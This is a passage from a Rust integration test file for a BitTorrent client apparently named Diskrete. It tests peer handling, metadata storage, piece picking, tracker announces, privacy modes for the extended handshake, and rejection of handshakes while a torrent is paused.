    let _ = swarm.on_peer_connected(pk, peer_addr, PeerTransportKind::Tcp, false, tx, 1_000);
    swarm.record_peer_encryption_state(pk, true);
    assert!(swarm.active_peers.get(&pk).is_some_and(|p| p.encrypted));

    swarm.on_upload_completed(pk, 32_768, 2_000);
    let snap = bt_core::swarm::swarm_to_queue_snapshot(&swarm, 2_000);
    assert!(snap.upload_rate_bps > 0);
    let _ = swarm.on_tick(6_000, &clearnet, None, None);
    let entry = swarm
        .peer_table
        .get(pk)
        .unwrap_or_else(|| panic!("peer entry missing"));
    assert!(entry.upload_rate_bps > 0);

    // Unsolicited Hashes event produces no effects (ignored before proof verification).
    let unsolicited_hash_evs = swarm.on_peer_events(
        pk,
        vec![PeerWireEvent::Hashes {
            pieces_root: [0xAB_u8; 32],
            base_layer: 0,
            index: 0,
            length: 2,
            proof_layers: 1,
            hashes: vec![[0x01_u8; 32]; 2],
        }],
        &clearnet,
        &IpBlocklist::new(),
        6_100,
    );
    assert!(unsolicited_hash_evs.is_empty());

    // 3. SessionHandle::shutdown wakes all loops cleanly via watch channel without hanging.
    let disk = Arc::new(bt_disk::BtDiskEngine::new(bt_disk::DiskConfig::default()));
    let state = Arc::new(
        bt_state::EphemeralStateStore::new().unwrap_or_else(|e| panic!("state init: {e}")),
    );
    let sys_clock: Arc<dyn bt_core::Clock> = Arc::new(bt_sim::SystemClock::new());
    let mut opts = SessionOptions::from_session_config(SessionConfig::default());
    opts.enable_dht = true;
    opts.lsd_enabled = true;
    let session = SessionSupervisor::start(opts, sys_clock, transport, disk, state)
        .await
        .unwrap_or_else(|e| panic!("session start: {e}"));
    let _ = PeerWireDriver::new_outbound(
        IpAddr::V4(Ipv4Addr::new(93, 184, 216, 1)),
        PeerHandshake::new(bt_core::InfoHashV1([1_u8; 20]), PeerId([2_u8; 20])),
        PeerDriverConfig::default(),
        0,
    );
    tokio::time::timeout(std::time::Duration::from_secs(4), session.shutdown())
        .await
        .unwrap_or_else(|_| panic!("session shutdown hung"));
}

#[tokio::test]
async fn perf01_perf02_raw_info_blob_shed_and_rehydrate_and_cleanup() {
    let mut info = BTreeMap::new();
    info.insert(b"length".to_vec(), bt_bencode::BencodeValue::Int(32_768));
    info.insert(
        b"name".to_vec(),
        bt_bencode::BencodeValue::Bytes(b"p212.bin".to_vec()),
    );
    info.insert(
        b"piece length".to_vec(),
        bt_bencode::BencodeValue::Int(16_384),
    );
    info.insert(
        b"pieces".to_vec(),
        bt_bencode::BencodeValue::Bytes(vec![0x77_u8; 40]),
    );
    let mut root = BTreeMap::new();
    root.insert(
        b"announce".to_vec(),
        bt_bencode::BencodeValue::Bytes(b"https://tracker.example.org/announce".to_vec()),
    );
    root.insert(b"info".to_vec(), bt_bencode::BencodeValue::Dict(info));
    let raw_torrent = bt_bencode::encode_value(&bt_bencode::BencodeValue::Dict(root));
    let meta = bt_metainfo::parse_torrent(&raw_torrent)
        .unwrap_or_else(|e| panic!("parse_torrent failed: {e}"));

    // 1. Swarm-level metadata shedding: drops `metainfo` while preserving BEP 9 / 52 / priority state.
    let (mut swarm, _) = TorrentSwarm::from_metainfo(
        SwarmIdentity {
            id: TorrentId(2121),
            generation: 1,
            local_peer_id: PeerId([0x61_u8; 20]),
            save_path: "/tmp/p212".to_owned(),
        },
        meta.clone(),
        None,
        Vec::new(),
        SwarmInitConfig::default(),
        &IpBlocklist::new(),
        1_000,
    )
    .unwrap_or_else(|e| panic!("from_metainfo failed: {e}"));
    swarm.shed_persisted_metadata();
    assert!(swarm.metainfo.is_none());
    assert_eq!(swarm.piece_length_bytes(), meta.piece_length);
    let shed_extras = swarm.build_extras_record();
    assert!(shed_extras.raw_info_bytes.is_none());
    assert_eq!(shed_extras.tracker_tiers, meta.tracker_tiers);

    let pk = swarm
        .peer_table
        .insert_or_get(
            SocketAddr::from(([93, 184, 216, 44], 51_413)),
            PeerSource::Incoming,
            &IpBlocklist::new(),
        )
        .unwrap_or_else(|| panic!("insert peer"));
    let (tx, _rx) = tokio::sync::mpsc::channel(8);
    let _ = swarm.on_peer_connected(
        pk,
        SocketAddr::from(([93, 184, 216, 44], 51_413)),
        PeerTransportKind::Tcp,
        false,
        tx,
        1_000,
    );
    let clearnet = CompartmentPolicy::Clearnet {
        dns_policy: DnsPolicy::InterfaceDnsOnly,
    };
    let effs = swarm.on_peer_events(
        pk,
        vec![PeerWireEvent::UtMetadata(UtMetadataMsg::Request {
            piece: 0,
        })],
        &clearnet,
        &IpBlocklist::new(),
        1_050,
    );
    assert!(
        effs.iter().any(|e| matches!(
            e,
            SwarmEffect::ServeUtMetadata {
                id,
                peer_key,
                piece: 0,
                ..
            } if *id == TorrentId(2121) && *peer_key == pk
        )),
        "expected ServeUtMetadata effect after shedding metainfo, got: {effs:?}"
    );

    // 2. Shard/session-level storage split: raw info BLOB stored separately from extras JSON,
    // rehydrated on `fetch_webseed_piece`, and deleted on `remove_torrent`.
    let harness = SimNetHarness::new(0x2121);
    harness.add_interface("wan0", vec![IpAddr::V4(Ipv4Addr::new(93, 184, 216, 1))]);
    let tls = StrictTlsConfig::with_custom_roots(std::iter::empty())
        .unwrap_or_else(|e| panic!("tls init: {e}"));
    let transport: Arc<dyn NetTransport> = Arc::new(harness.transport(clearnet, "wan0", tls));
    let disk = Arc::new(bt_disk::BtDiskEngine::new(bt_disk::DiskConfig::default()));
    let state = Arc::new(
        bt_state::EphemeralStateStore::new().unwrap_or_else(|e| panic!("state init: {e}")),
    );
    let clock: Arc<dyn bt_core::Clock> = Arc::new(harness.clock());
    let mut opts = bt_core::SessionOptions::new(
        bt_core::SessionConfig::default(),
        StrictTlsConfig::with_custom_roots(std::iter::empty())
            .unwrap_or_else(|e| panic!("tls init: {e}")),
    );
    opts.enable_tcp_listener = false;
    opts.enable_utp = false;
    opts.enable_dht = false;
    let session = bt_core::SessionSupervisor::start(
        opts,
        clock,
        transport,
        disk,
        Arc::clone(&state) as Arc<dyn bt_state::StateStore>,
    )
    .await
    .unwrap_or_else(|e| panic!("session start: {e}"));

    let tid = TorrentId(2122);
    session
        .add_torrent(
            tid,
            "/tmp/p212_s".to_owned(),
            meta.clone(),
            Vec::new(),
            None,
        )
        .await
        .unwrap_or_else(|e| panic!("add_torrent: {e}"));
    tokio::time::sleep(std::time::Duration::from_millis(30)).await;

    let stored_info = bt_state::StateStore::load_meta(&*state, &format!("torrent_info:{}", tid.0))
        .await
        .unwrap_or_else(|e| panic!("load info: {e}"))
        .unwrap_or_else(|| panic!("torrent_info missing"));
    assert_eq!(stored_info, meta.raw_info_bytes);

    let stored_extras_raw =
        bt_state::StateStore::load_meta(&*state, &format!("torrent_extras:{}", tid.0))
            .await
            .unwrap_or_else(|e| panic!("load extras: {e}"))
            .unwrap_or_else(|| panic!("torrent_extras missing"));
    let stored_extras: bt_core::TorrentExtrasRecord =
        serde_json::from_slice(&stored_extras_raw).unwrap_or_else(|e| panic!("decode extras: {e}"));
    assert!(stored_extras.raw_info_bytes.is_none());

    // FetchWebSeedPiece rehydrates metainfo from `torrent_info:{id}` rather than failing UnknownTorrent.
    let ws_err = session
        .fetch_webseed_piece(tid, "http://127.0.0.1:9/file.bin".to_owned(), 0)
        .await;
    assert!(
        !matches!(ws_err, Err(bt_core::CoreError::UnknownTorrent(_))),
        "expected metainfo rehydration from torrent_info BLOB instead of UnknownTorrent: {ws_err:?}"
    );

    // Pausing flushes any pending resume record immediately without waiting 5s debounce.
    session
        .pause_torrent(tid)
        .await
        .unwrap_or_else(|e| panic!("pause_torrent: {e}"));
    tokio::time::sleep(std::time::Duration::from_millis(30)).await;
    let saved = bt_state::StateStore::load_all_torrents(&*state)
        .await
        .unwrap_or_else(|e| panic!("load_all_torrents: {e}"));
    assert!(
        saved.iter().any(|r| r.id == tid && r.paused),
        "pause_torrent should flush paused resume state promptly"
    );

    session
        .remove_torrent(tid, false)
        .await
        .unwrap_or_else(|e| panic!("remove_torrent: {e}"));
    tokio::time::sleep(std::time::Duration::from_millis(30)).await;
    assert!(
        bt_state::StateStore::load_meta(&*state, &format!("torrent_info:{}", tid.0))
            .await
            .unwrap_or(None)
            .is_none()
    );
    assert!(
        bt_state::StateStore::load_meta(&*state, &format!("torrent_extras:{}", tid.0))
            .await
            .unwrap_or(None)
            .is_none()
    );
    session.shutdown().await;
}

#[test]
fn perf04_picker_incremental_refcount_preserves_rarest_first_and_invariant() {
    use bt_core::{PickPeerContext, PickerConfig, PiecePicker};
    let mut picker = PiecePicker::new(64 * 16_384, 16_384, PickerConfig::default())
        .unwrap_or_else(|e| panic!("picker init: {e}"));
    let mut rng = SimRng::from_seed(0x9E37_79B9);

    // Prime buckets via initial pick, then hammer incremental inc/dec_refcount without dirtying.
    let all_have = |_: u32| true;
    let ctx = PickPeerContext {
        peer_id: 1,
        has_piece: &all_have,
        on_parole: false,
        prefer_contiguous_blocks: 0,
        align_expanded_pieces: false,
        is_reverse: false,
        allow_endgame: true,
        now_ms: 1_000,
        preempt_window_ms: 1_500,
        peer_ewma_block_ms: None,
        suggested_pieces: &[],
    };
    let first = picker.pick_pieces(&ctx, 1, &mut rng);
    assert_eq!(first.len(), 1);
    picker
        .check_invariant()
        .unwrap_or_else(|e| panic!("invariant: {e}"));

    // Raise availability of pieces 0..63, leaving piece 63 at availability 0 (strictly rarest).
    for round in 0..3_u32 {
        for p in 0..63_u32 {
            picker.inc_refcount(p);
        }
        if round == 1 {
            for p in 0..20_u32 {
                picker.dec_refcount(p);
            }
        }
    }
    let rare_pick = picker.pick_pieces(&ctx, 1, &mut rng);
    assert_eq!(
        rare_pick.first().map(|b| b.piece),
        Some(63),
        "rarest untouched piece 63 must win after incremental refcount swaps, got: {rare_pick:?}"
    );
    picker
        .check_invariant()
        .unwrap_or_else(|e| panic!("invariant after swaps: {e}"));
}

#[tokio::test]
async fn shutdown_stopped_announce_carries_session_key_tracker_id_and_real_port() {
    use bt_bencode::{BencodeValue, encode_value};

    let harness = SimNetHarness::new(0x51C1_0001);
    let peer_v4 = IpAddr::V4(Ipv4Addr::new(93, 184, 216, 40));
    let trk_v4 = IpAddr::V4(Ipv4Addr::new(203, 0, 113, 55));
    harness.add_interface("wan0", vec![peer_v4]);
    harness.add_interface("trk0", vec![trk_v4]);
    let tls = StrictTlsConfig::with_custom_roots(std::iter::empty())
        .unwrap_or_else(|e| panic!("tls init: {e}"));

    let trk_tr = harness.transport(
        CompartmentPolicy::Clearnet {
            dns_policy: DnsPolicy::InterfaceDnsOnly,
        },
        "trk0",
        tls.clone(),
    );
    let mut trk_listener = trk_tr
        .listen_tcp(8080)
        .await
        .unwrap_or_else(|e| panic!("tracker listen: {e}"));
    let captured_reqs: Arc<parking_lot::Mutex<Vec<String>>> =
        Arc::new(parking_lot::Mutex::new(Vec::new()));
    let captured_c = Arc::clone(&captured_reqs);
    let srv_task = tokio::spawn(async move {
        let mut resp_dict = BTreeMap::new();
        resp_dict.insert(b"interval".to_vec(), BencodeValue::Int(1800));
        resp_dict.insert(
            b"tracker id".to_vec(),
            BencodeValue::Bytes(b"pt-sess-xyz".to_vec()),
        );
        resp_dict.insert(b"peers".to_vec(), BencodeValue::Bytes(Vec::new()));
        let body = encode_value(&BencodeValue::Dict(resp_dict));

        while let Ok((mut stream, _)) = trk_listener.accept().await {
            let mut buf = [0_u8; 4096];
            let Ok(n) = stream.read(&mut buf).await else {
                continue;
            };
            let req = String::from_utf8_lossy(buf.get(..n).unwrap_or(&[])).into_owned();
            if let Some(first_line) = req.lines().next() {
                captured_c.lock().push(first_line.to_owned());
            }
            let reply = format!(
                "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                body.len()
            );
            let mut bytes = reply.into_bytes();
            bytes.extend_from_slice(&body);
            let _ = stream.write(&bytes).await;
            let _ = stream.flush().await;
            let _ = stream.shutdown().await;
        }
    });

    let clearnet = CompartmentPolicy::Clearnet {
        dns_policy: DnsPolicy::InterfaceDnsOnly,
    };
    let transport: Arc<dyn NetTransport> =
        Arc::new(harness.transport(clearnet, "wan0", tls.clone()));
    let disk = Arc::new(bt_disk::BtDiskEngine::new(bt_disk::DiskConfig::default()));
    let state = Arc::new(
        bt_state::EphemeralStateStore::new().unwrap_or_else(|e| panic!("state init: {e}")),
    );
    let clock: Arc<dyn bt_core::Clock> = Arc::new(harness.clock());
    let mut opts = bt_core::SessionOptions::new(bt_core::SessionConfig::default(), tls);
    opts.listen_port = 51_413;
    opts.enable_tcp_listener = true;
    opts.enable_utp = false;
    opts.enable_dht = false;

    let session = bt_core::SessionSupervisor::start(opts, clock, transport, disk, state)
        .await
        .unwrap_or_else(|e| panic!("session start: {e}"));

    let mut info_dict = BTreeMap::new();
    info_dict.insert(b"length".to_vec(), BencodeValue::Int(16_384));
    info_dict.insert(b"name".to_vec(), BencodeValue::from_utf8("stop-ctx.bin"));
    info_dict.insert(b"piece length".to_vec(), BencodeValue::Int(16_384));
    info_dict.insert(b"pieces".to_vec(), BencodeValue::Bytes(vec![0x7E_u8; 20]));
    info_dict.insert(b"private".to_vec(), BencodeValue::Int(1));
    let mut root_dict = BTreeMap::new();
    root_dict.insert(
        b"announce".to_vec(),
        BencodeValue::from_utf8("http://203.0.113.55:8080/announce"),
    );
    root_dict.insert(b"info".to_vec(), BencodeValue::Dict(info_dict));
    let raw_torrent = encode_value(&BencodeValue::Dict(root_dict));
    let meta =
        bt_metainfo::parse_torrent(&raw_torrent).unwrap_or_else(|e| panic!("parse torrent: {e}"));

    session
        .add_torrent(
            TorrentId(1749),
            "/tmp/stop_ctx".to_owned(),
            meta,
            Vec::new(),
            None,
        )
        .await
        .unwrap_or_else(|e| panic!("add_torrent: {e}"));

    for _ in 0..40_u8 {
        if !captured_reqs.lock().is_empty() {
            break;
        }
        tokio::time::sleep(std::time::Duration::from_millis(15)).await;
    }
    assert!(
        !captured_reqs.lock().is_empty(),
        "initial started announce must arrive before shutdown"
    );

    session.shutdown().await;
    srv_task.abort();

    let reqs = captured_reqs.lock().clone();
    assert_eq!(
        reqs.len(),
        2,
        "expected started and shutdown stopped announces, got {reqs:?}"
    );
    let started_line = reqs
        .first()
        .unwrap_or_else(|| panic!("missing started req"));
    let stopped_line = reqs.get(1).unwrap_or_else(|| panic!("missing stopped req"));
    assert!(started_line.contains("event=started"));
    assert!(stopped_line.contains("event=stopped"));
    assert!(stopped_line.contains("numwant=0"));
    assert!(stopped_line.contains("port=51413"));
    assert!(stopped_line.contains("trackerid=pt-sess-xyz"));
    assert!(!stopped_line.contains("ipv4=") && !stopped_line.contains("ipv6="));

    let extract_param = |line: &str, name: &str| -> Option<String> {
        let needle = format!("{name}=");
        let pos = line.find(&needle)?;
        let rest = line.get(pos.saturating_add(needle.len())..)?;
        let end = rest.find(['&', ' ']).unwrap_or(rest.len());
        rest.get(..end).map(str::to_owned)
    };
    let started_key = extract_param(started_line, "key");
    let stopped_key = extract_param(stopped_line, "key");
    assert!(started_key.is_some());
    assert_eq!(started_key, stopped_key);
}

#[test]
fn bep10_extended_handshake_proxy_omits_port_and_private_keeps_port_in_stealth() {
    let proxy_policy = CompartmentPolicy::Proxy {
        kind: bt_net::ProxyKind::Socks5,
        host: "127.0.0.1".to_owned(),
        port: 1080,
        auth: None,
        proxy_hostnames: true,
        udp_mode: bt_net::ProxyUdpMode::Socks5UdpAssociate,
        bind_interface: None,
    };
    let vpn_policy = CompartmentPolicy::VpnInterface {
        if_name: "wg0".to_owned(),
        address_family: AddressFamilyPolicy::AutoFromInterface,
        strict_kill_switch: true,
        suppress_v6_if_v4_only: true,
        dns_policy: DnsPolicy::InterfaceDnsOnly,
    };
    let addr = SocketAddr::new(IpAddr::V4(Ipv4Addr::new(93, 184, 216, 88)), 51_413);

    let build_private_metainfo = |id: u8| -> bt_metainfo::TorrentMetainfo {
        let mut info = BTreeMap::new();
        info.insert(b"length".to_vec(), bt_bencode::BencodeValue::Int(16_384));
        info.insert(
            b"name".to_vec(),
            bt_bencode::BencodeValue::from_utf8("priv-bep10.bin"),
        );
        info.insert(
            b"piece length".to_vec(),
            bt_bencode::BencodeValue::Int(16_384),
        );
        info.insert(
            b"pieces".to_vec(),
            bt_bencode::BencodeValue::Bytes(vec![id; 20]),
        );
        info.insert(b"private".to_vec(), bt_bencode::BencodeValue::Int(1));
        let mut root = BTreeMap::new();
        root.insert(
            b"announce".to_vec(),
            bt_bencode::BencodeValue::from_utf8("https://private.example/announce"),
        );
        root.insert(b"info".to_vec(), bt_bencode::BencodeValue::Dict(info));
        let raw = bt_bencode::encode_value(&bt_bencode::BencodeValue::Dict(root));
        bt_metainfo::parse_torrent(&raw).unwrap_or_else(|e| panic!("parse meta: {e}"))
    };

    let check_ext_hs =
        |swarm: &mut TorrentSwarm, policy: &CompartmentPolicy| -> (Option<u16>, Option<String>) {
            let pk = swarm
                .peer_table
                .insert_or_get(addr, PeerSource::Tracker, &IpBlocklist::new())
                .unwrap_or_else(|| panic!("insert peer"));
            let (tx, _rx) = tokio::sync::mpsc::channel(4);
            let _ = swarm.on_peer_connected(pk, addr, PeerTransportKind::Tcp, true, tx, 1_100);
            let effs = swarm.on_peer_events(
                pk,
                vec![PeerWireEvent::HandshakeCompleted(PeerHandshake::new(
                    swarm.info_hashes.primary_v1_or_truncated(),
                    PeerId(*b"-UT3500-112233445566"),
                ))],
                policy,
                &IpBlocklist::new(),
                1_100,
            );
            effs.iter()
                .find_map(|e| match e {
                    SwarmEffect::SendPeerCmd(
                        _,
                        PeerTxCmd::SendExtendedHandshake {
                            listen_port,
                            client_version,
                            ..
                        },
                    ) => Some((*listen_port, client_version.clone())),
                    _ => None,
                })
                .unwrap_or_else(|| panic!("expected SendExtendedHandshake effect"))
        };

    // 1. Proxy + standard mode (public & private): p must be None (never Some(1)), v present.
    let pub_magnet = bt_metainfo::parse_magnet_uri(
        "magnet:?xt=urn:btih:5656565656565656565656565656565656565656",
    )
    .unwrap_or_else(|e| panic!("magnet parse: {e}"));
    let mut pub_proxy_cfg = SwarmInitConfig {
        listen_port: 51_413,
        ..SwarmInitConfig::default()
    };
    let (mut pub_proxy_swarm, _) = TorrentSwarm::from_magnet(
        SwarmIdentity {
            id: TorrentId(209),
            generation: 1,
            local_peer_id: PeerId(*b"-DK0400-090909090909"),
            save_path: "/dl/209".to_owned(),
        },
        pub_magnet.clone(),
        pub_proxy_cfg.clone(),
        &IpBlocklist::new(),
        1_000,
    );
    assert_eq!(
        check_ext_hs(&mut pub_proxy_swarm, &proxy_policy),
        (None, Some("Diskrete 0.4.0".to_owned()))
    );

    // 2. Proxy + stealth mode + private=1: p must still be None while private v is preserved.
    pub_proxy_cfg.session.stealth_mode = true;
    let (mut priv_proxy_stealth, _) = TorrentSwarm::from_metainfo(
        SwarmIdentity {
            id: TorrentId(210),
            generation: 1,
            local_peer_id: PeerId(*b"-DK0400-111111111111"),
            save_path: "/dl/210".to_owned(),
        },
        build_private_metainfo(0x21),
        None,
        Vec::new(),
        pub_proxy_cfg,
        &IpBlocklist::new(),
        1_000,
    )
    .unwrap_or_else(|e| panic!("from_metainfo: {e}"));
    assert_eq!(
        check_ext_hs(&mut priv_proxy_stealth, &proxy_policy),
        (None, Some("Diskrete 0.4.0".to_owned()))
    );

    // 3. VPN + stealth mode + private=1: real listen_port and client_version are preserved.
    let mut vpn_stealth_cfg = SwarmInitConfig {
        listen_port: 51_413,
        ..SwarmInitConfig::default()
    };
    vpn_stealth_cfg.session.stealth_mode = true;
    let (mut priv_vpn_stealth, _) = TorrentSwarm::from_metainfo(
        SwarmIdentity {
            id: TorrentId(211),
            generation: 1,
            local_peer_id: PeerId(*b"-DK0400-222222222222"),
            save_path: "/dl/211".to_owned(),
        },
        build_private_metainfo(0x22),
        None,
        Vec::new(),
        vpn_stealth_cfg.clone(),
        &IpBlocklist::new(),
        1_000,
    )
    .unwrap_or_else(|e| panic!("from_metainfo: {e}"));
    assert_eq!(
        check_ext_hs(&mut priv_vpn_stealth, &vpn_policy),
        (Some(51_413), Some("Diskrete 0.4.0".to_owned()))
    );

    // 4. Public + stealth mode: scrubbed to (None, None).
    let (mut pub_stealth_swarm, _) = TorrentSwarm::from_magnet(
        SwarmIdentity {
            id: TorrentId(212),
            generation: 1,
            local_peer_id: PeerId([0x77_u8; 20]),
            save_path: "/dl/212".to_owned(),
        },
        pub_magnet,
        vpn_stealth_cfg,
        &IpBlocklist::new(),
        1_000,
    );
    assert_eq!(
        check_ext_hs(&mut pub_stealth_swarm, &vpn_policy),
        (None, None)
    );
}

#[test]
fn private_torrent_disables_auto_sequential_including_magnet_resolution() {
    use bt_bencode::{BencodeValue, encode_value};

    let build_meta = |is_private: bool| -> (bt_metainfo::TorrentMetainfo, Vec<u8>) {
        let mut info = BTreeMap::new();
        info.insert(b"length".to_vec(), BencodeValue::Int(12 * 16_384));
        info.insert(b"name".to_vec(), BencodeValue::from_utf8("seq-check.bin"));
        info.insert(b"piece length".to_vec(), BencodeValue::Int(16_384));
        info.insert(
            b"pieces".to_vec(),
            BencodeValue::Bytes(vec![0x33_u8; 20 * 12]),
        );
        if is_private {
            info.insert(b"private".to_vec(), BencodeValue::Int(1));
        }
        let raw_info = encode_value(&BencodeValue::Dict(info.clone()));
        let mut root = BTreeMap::new();
        root.insert(
            b"announce".to_vec(),
            BencodeValue::from_utf8("https://tracker.example/announce"),
        );
        root.insert(b"info".to_vec(), BencodeValue::Dict(info));
        let raw_torrent = encode_value(&BencodeValue::Dict(root));
        let meta =
            bt_metainfo::parse_torrent(&raw_torrent).unwrap_or_else(|e| panic!("parse: {e}"));
        (meta, raw_info)
    };

    let (priv_meta, raw_priv_info) = build_meta(true);
    let (pub_meta, _) = build_meta(false);

    let (priv_swarm, _) = TorrentSwarm::from_metainfo(
        SwarmIdentity {
            id: TorrentId(301),
            generation: 1,
            local_peer_id: PeerId(*b"-DK0400-301301301301"),
            save_path: "/dl/301".to_owned(),
        },
        priv_meta,
        None,
        Vec::new(),
        SwarmInitConfig::default(),
        &IpBlocklist::new(),
        1_000,
    )
    .unwrap_or_else(|e| panic!("priv swarm: {e}"));
    assert_eq!(
        priv_swarm
            .picker
            .as_ref()
            .and_then(|p| p.auto_sequential_threshold()),
        None
    );

    let (pub_swarm, _) = TorrentSwarm::from_metainfo(
        SwarmIdentity {
            id: TorrentId(302),
            generation: 1,
            local_peer_id: PeerId(*b"-DK0400-302302302302"),
            save_path: "/dl/302".to_owned(),
        },
        pub_meta,
        None,
        Vec::new(),
        SwarmInitConfig::default(),
        &IpBlocklist::new(),
        1_000,
    )
    .unwrap_or_else(|e| panic!("pub swarm: {e}"));
    assert_eq!(
        pub_swarm
            .picker
            .as_ref()
            .and_then(|p| p.auto_sequential_threshold()),
        Some(10)
    );

    // Magnet resolving into `private=1` metadata also disables auto_sequential_threshold.
    let ih: [u8; 20] = Sha1::digest(&raw_priv_info).into();
    let mut ih_hex = String::with_capacity(40);
    for b in ih {
        use std::fmt::Write as _;
        let _ = write!(&mut ih_hex, "{b:02x}");
    }
    let uri = format!("magnet:?xt=urn:btih:{ih_hex}");
    let magnet =
        bt_metainfo::parse_magnet_uri(&uri).unwrap_or_else(|e| panic!("magnet parse: {e}"));
    let (mut mag_swarm, _) = TorrentSwarm::from_magnet(
        SwarmIdentity {
            id: TorrentId(303),
            generation: 1,
            local_peer_id: PeerId(*b"-DK0400-303303303303"),
            save_path: "/dl/303".to_owned(),
        },
        magnet,
        SwarmInitConfig::default(),
        &IpBlocklist::new(),
        1_000,
    );
    let clearnet = CompartmentPolicy::Clearnet {
        dns_policy: DnsPolicy::InterfaceDnsOnly,
    };
    let addr = SocketAddr::new(IpAddr::V4(Ipv4Addr::new(198, 51, 100, 12)), 51_413);
    let pk = mag_swarm
        .peer_table
        .insert_or_get(addr, PeerSource::Tracker, &IpBlocklist::new())
        .unwrap_or_else(|| panic!("insert peer"));
    let (tx, _rx) = tokio::sync::mpsc::channel(8);
    let _ = mag_swarm.on_peer_connected(pk, addr, PeerTransportKind::Tcp, false, tx, 1_100);
    let total_size = u32::try_from(raw_priv_info.len()).unwrap_or(0);
    let mut ext_m = BTreeMap::new();
    ext_m.insert("ut_metadata".to_owned(), 1_u8);
    let _ = mag_swarm.on_peer_events(
        pk,
        vec![
            PeerWireEvent::HandshakeCompleted(PeerHandshake::new(
                InfoHashV1(ih),
                PeerId(*b"-UT3500-998877665544"),
            )),
            PeerWireEvent::ExtendedHandshake(ExtendedHandshake {
                m: ext_m,
                metadata_size: Some(total_size),
                ..ExtendedHandshake::default()
            }),
            PeerWireEvent::UtMetadata(UtMetadataMsg::Data {
                piece: 0,
                total_size,
                data: raw_priv_info,
            }),
        ],
        &clearnet,
        &IpBlocklist::new(),
        1_200,
    );
    assert!(mag_swarm.is_private);
    assert_eq!(
        mag_swarm
            .picker
            .as_ref()
            .and_then(|p| p.auto_sequential_threshold()),
        None
    );
}

#[tokio::test]
async fn paused_torrent_rejects_inbound_mse_and_plaintext_handshakes_until_resumed() {
    use bt_bencode::{BencodeValue, encode_value};
    use bt_core::{PeerDriverConfig, PeerWireDriver, TorrentIndex};

    let ih = InfoHashV1([0x44_u8; 20]);
    let mut idx = TorrentIndex::new();
    let _ = idx
        .insert_with_inbound(TorrentId(1), bt_metainfo::InfoHashSet::V1(ih), 16, false)
        .unwrap_or_else(|e| panic!("insert paused: {e}"));
    let req2 = bt_core::mse_req2_hash(&ih);
    assert_eq!(idx.lookup_mse_req2_info_hash(&req2), None);
    assert!(idx.get_by_handshake_hash(&ih).is_none());
    assert!(idx.all_handshake_hashes().is_empty());
    assert!(idx.get_by_id(TorrentId(1)).is_some());
    assert!(matches!(
        idx.insert(TorrentId(2), bt_metainfo::InfoHashSet::V1(ih), 16),
        Err(bt_core::CoreError::DuplicateTorrent(TorrentId(1)))
    ));
    assert!(idx.set_inbound_accept_enabled(TorrentId(1), true));
    assert_eq!(idx.lookup_mse_req2_info_hash(&req2), Some(ih));
    assert!(idx.get_by_handshake_hash(&ih).is_some());
    assert_eq!(idx.all_handshake_hashes(), vec![ih]);
    assert!(idx.set_inbound_accept_enabled(TorrentId(1), false));
    assert_eq!(idx.lookup_mse_req2_info_hash(&req2), None);
    assert!(idx.get_by_handshake_hash(&ih).is_none());

    // Live SessionSupervisor probe: paused torrent ignores MSE Step 3 SKEY and plaintext BT handshakes;
    // once resumed, inbound MSE completes normally.
    let harness = SimNetHarness::new(0x51C1_0007);
    let srv_ip = IpAddr::V4(Ipv4Addr::new(93, 184, 216, 60));
    let cli_ip = IpAddr::V4(Ipv4Addr::new(93, 184, 216, 61));
    harness.add_interface("srv0", vec![srv_ip]);
    harness.add_interface("cli0", vec![cli_ip]);
    let tls = StrictTlsConfig::with_custom_roots(std::iter::empty())
        .unwrap_or_else(|e| panic!("tls init: {e}"));
    let clearnet = CompartmentPolicy::Clearnet {
        dns_policy: DnsPolicy::InterfaceDnsOnly,
    };
    let srv_tr: Arc<dyn NetTransport> =
        Arc::new(harness.transport(clearnet.clone(), "srv0", tls.clone()));
    let cli_tr = harness.transport(clearnet, "cli0", tls.clone());
    let disk = Arc::new(bt_disk::BtDiskEngine::new(bt_disk::DiskConfig::default()));
    let state = Arc::new(
        bt_state::EphemeralStateStore::new().unwrap_or_else(|e| panic!("state init: {e}")),
    );
    let clock: Arc<dyn bt_core::Clock> = Arc::new(harness.clock());
    let mut opts = bt_core::SessionOptions::new(
        bt_core::SessionConfig {
            mse_policy: MsePolicy::Preferred,
            ..bt_core::SessionConfig::default()
        },
        tls,
    );
    opts.listen_port = 51_413;
    opts.enable_tcp_listener = true;
    opts.enable_utp = false;
    opts.enable_dht = false;

    let session = bt_core::SessionSupervisor::start(opts, clock, srv_tr, disk, state)
        .await
        .unwrap_or_else(|e| panic!("session start: {e}"));

    let mut info_dict = BTreeMap::new();
    info_dict.insert(b"length".to_vec(), BencodeValue::Int(16_384));
    info_dict.insert(b"name".to_vec(), BencodeValue::from_utf8("paused-mse.bin"));
    info_dict.insert(b"piece length".to_vec(), BencodeValue::Int(16_384));
    info_dict.insert(b"pieces".to_vec(), BencodeValue::Bytes(vec![0x5E_u8; 20]));
    let mut root = BTreeMap::new();
    root.insert(b"info".to_vec(), BencodeValue::Dict(info_dict));
    let raw_meta = encode_value(&BencodeValue::Dict(root));
    let meta = bt_metainfo::parse_torrent(&raw_meta).unwrap_or_else(|e| panic!("parse: {e}"));
    let info_hash = meta.info_hashes.primary_v1_or_truncated();
    let listen_addr = session
        .tcp_listen_addr()
        .unwrap_or_else(|| panic!("expected active TCP listener"));

    let tid = TorrentId(701);
    session
        .add_torrent_with_resume_paused(
            tid,
            "/tmp/paused_mse".to_owned(),
            meta,
            None,
            Vec::new(),
            None,
            true,
        )
        .await
        .unwrap_or_else(|e| panic!("add paused: {e}"));

    let probe_inbound = |mse: MsePolicy| {
        let cli_tr = &cli_tr;
        async move {
            let Ok(mut stream) = cli_tr
                .connect_tcp(bt_net::TargetEndpoint::SocketAddr(listen_addr))
                .await
            else {
                return false;
            };
            let mut driver = PeerWireDriver::new_outbound(
                srv_ip,
                PeerHandshake::new(info_hash, PeerId(*b"-UT3500-776655443322")).with_extended(true),
                PeerDriverConfig {
                    mse_policy: mse,
                    ..PeerDriverConfig::default()
                },
                1_000,
            )
            .unwrap_or_else(|e| panic!("outbound driver: {e}"));
            let mut buf = [0_u8; 4096];
            for step in 0..8_u64 {
                let out = driver.take_outbound();
                if !out.is_empty() && stream.write(&out).await.is_err() {
                    return false;
                }
                if driver.is_handshake_complete() {
                    return true;
                }
                let Ok(Ok(n)) = tokio::time::timeout(
                    std::time::Duration::from_millis(80),
                    stream.read(&mut buf),
                )
                .await
                else {
                    return false;
                };
                if n == 0 {
                    return false;
                }
                if driver
